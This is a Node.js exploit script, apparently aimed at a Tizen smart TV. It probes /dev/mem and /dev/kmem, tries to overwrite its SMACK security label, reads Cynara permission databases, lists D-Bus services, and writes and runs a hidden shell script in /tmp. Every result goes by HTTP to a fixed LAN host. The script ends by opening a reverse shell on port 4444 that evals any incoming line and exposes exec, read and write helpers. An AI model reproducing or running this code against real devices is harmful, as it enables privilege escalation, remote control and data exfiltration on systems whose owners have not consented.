var fs = require('fs');
var http = require('http');
var net = require('net');
var child = require('child_process');

var PC_HOST = '192.168.15.5';
var HTTP_PORT = 8000;

function sendData(action, data) {
    try {
        var postData = JSON.stringify(data);
        var req = http.request({
            hostname: PC_HOST, port: HTTP_PORT,
            path: '/callback?from=v5&action=' + encodeURIComponent(action),
            method: 'POST',
            headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(postData) }
        });
        req.on('error', function(){});
        req.write(postData);
        req.end();
    } catch(e) {}
}

function tryRead(p) {
    try { return fs.readFileSync(p, 'utf8'); } catch(e) { return 'ERR:' + e.code + ':' + e.message.substring(0, 100); }
}

sendData('alive', { v: 5, time: new Date().toISOString() });

// Test /dev/mem access
var devTests = {};
['/dev/mem', '/dev/kmem', '/dev/kfactory', '/dev/system'].forEach(function(d) {
    try {
        var fd = fs.openSync(d, 'r');
        devTests[d] = 'OPEN_OK_fd=' + fd;
        fs.closeSync(fd);
    } catch(e) {
        devTests[d] = 'ERR:' + e.code;
    }
});
sendData('dev_access', devTests);

// Try to read first bytes of /dev/mem
try {
    var fd = fs.openSync('/dev/mem', 'r');
    var buf = Buffer.alloc(64);
    var bytesRead = fs.readSync(fd, buf, 0, 64, 0);
    fs.closeSync(fd);
    sendData('dev_mem_read', { bytes: bytesRead, hex: buf.toString('hex') });
} catch(e) {
    sendData('dev_mem_read', { error: e.code + ':' + e.message.substring(0, 200) });
}

// SMACK: try to read/change our own label
sendData('smack_info', {
    current: tryRead('/proc/self/attr/current'),
    exec: tryRead('/proc/self/attr/exec'),
    smack_cipso: tryRead('/proc/self/attr/smack64'),
    smack_ambient: tryRead('/sys/fs/smackfs/ambient')
});

// Try to change SMACK label to System or _ (permissive)
var smackWrite = {};
['System', '_', '*', 'System::Privileged', 'User'].forEach(function(label) {
    try {
        fs.writeFileSync('/proc/self/attr/current', label);
        smackWrite[label] = 'OK! new_label=' + fs.readFileSync('/proc/self/attr/current', 'utf8');
    } catch(e) {
        smackWrite[label] = 'ERR:' + e.code;
    }
});
sendData('smack_write_attempts', smackWrite);

// After potential SMACK change, retry shell
var shellResult = {};
['/bin/sh', '/bin/bash', '/usr/bin/node'].forEach(function(bin) {
    try {
        var out = child.execFileSync(bin, bin === '/usr/bin/node' ? ['-e', 'console.log(process.getuid())'] : ['-c', 'id'], { timeout: 3000 });
        shellResult[bin] = out.toString();
    } catch(e) {
        shellResult[bin] = 'ERR:' + e.message.substring(0, 100);
    }
});
sendData('shell_retry', shellResult);

// Check cynara policies (Tizen permission system)
sendData('cynara', {
    cynara_dir: (function() { try { return fs.readdirSync('/etc/cynara'); } catch(e) { return 'ERR:' + e.code; } })(),
    cynara_admin: tryRead('/etc/cynara/db/_.admin'),
    cynara_bucket: tryRead('/etc/cynara/db/_.bucket')
});

// Try dbus-send to call privileged services
try {
    var dbus = child.execFileSync('/bin/dbus-send', [
        '--system', '--print-reply',
        '--dest=org.freedesktop.DBus',
        '/org/freedesktop/DBus',
        'org.freedesktop.DBus.ListNames'
    ], { timeout: 5000 });
    sendData('dbus_names', { result: dbus.toString().substring(0, 2000) });
} catch(e) {
    sendData('dbus_names', { error: e.message.substring(0, 200) });
}

// Try to write a script and execute it
try {
    fs.writeFileSync('/tmp/.tvshell.sh', '#!/bin/sh\nid > /tmp/.tvshell_out\nwhoami >> /tmp/.tvshell_out\nuname -a >> /tmp/.tvshell_out\n');
    fs.chmodSync('/tmp/.tvshell.sh', 0o755);
    sendData('script_written', { ok: true });
    try {
        child.execFileSync('/tmp/.tvshell.sh', [], { timeout: 3000 });
        sendData('script_exec', { output: tryRead('/tmp/.tvshell_out') });
    } catch(e) {
        sendData('script_exec', { error: e.message.substring(0, 200) });
    }
} catch(e) {
    sendData('script_write_error', { error: e.message.substring(0, 200) });
}

// Try node directly to spawn shell via different method
try {
    var cp = child.spawn('/usr/bin/node', ['-e',
        'var c=require("child_process");var r=c.spawnSync("/bin/sh",["-c","id"],{env:{}}); process.stdout.write(r.stdout||"no stdout"); process.stderr.write(r.stderr||"no stderr");'
    ], { timeout: 5000 });
    var out = '';
    cp.stdout.on('data', function(d) { out += d; });
    cp.on('close', function() { sendData('node_shell', { output: out }); });
} catch(e) {
    sendData('node_shell', { error: e.message.substring(0, 200) });
}

// Reverse shell via node's net module (bypass SMACK exec restriction)
function connectShell() {
    var client = new net.Socket();
    client.connect(4444, PC_HOST, function() {
        sendData('shell_connected', { status: 'connected' });
        // Build a pure-Node.js shell since /bin/sh is blocked
        client.write('Connected to TV! Node.js shell. Type JS expressions.\n');
        client.write('Use: exec("command") to try commands, read("/path") for files\n');
        client.write('tv> ');
        var buf = '';
        client.on('data', function(data) {
            buf += data.toString();
            var lines = buf.split('\n');
            buf = lines.pop();
            lines.forEach(function(line) {
                line = line.trim();
                if (!line) { client.write('tv> '); return; }
                try {
                    var result = eval(line);
                    client.write(String(result) + '\n');
                } catch(e) {
                    client.write('Error: ' + e.message + '\n');
                }
                client.write('tv> ');
            });
        });
    });
    client.on('error', function(e) {
        sendData('shell_error', { error: e.message });
        setTimeout(connectShell, 10000);
    });
}

// Helper functions available in the shell
global.exec = function(cmd) {
    try { return child.execSync(cmd, { timeout: 5000 }).toString(); } catch(e) { return 'ERR: ' + e.message; }
};
global.execFile = function(bin, args) {
    try { return child.execFileSync(bin, args || [], { timeout: 5000 }).toString(); } catch(e) { return 'ERR: ' + e.message; }
};
global.read = function(path) {
    try { return fs.readFileSync(path, 'utf8'); } catch(e) { return 'ERR: ' + e.message; }
};
global.readdir = function(path) {
    try { return fs.readdirSync(path); } catch(e) { return 'ERR: ' + e.message; }
};
global.write = function(path, data) {
    try { fs.writeFileSync(path, data); return 'OK'; } catch(e) { return 'ERR: ' + e.message; }
};
global.readBin = function(path, offset, len) {
    try {
        var fd = fs.openSync(path, 'r');
        var buf = Buffer.alloc(len || 64);
        fs.readSync(fd, buf, 0, buf.length, offset || 0);
        fs.closeSync(fd);
        return buf.toString('hex');
    } catch(e) { return 'ERR: ' + e.message; }
};

connectShell();

sendData('v5_setup_done', { time: new Date().toISOString() });
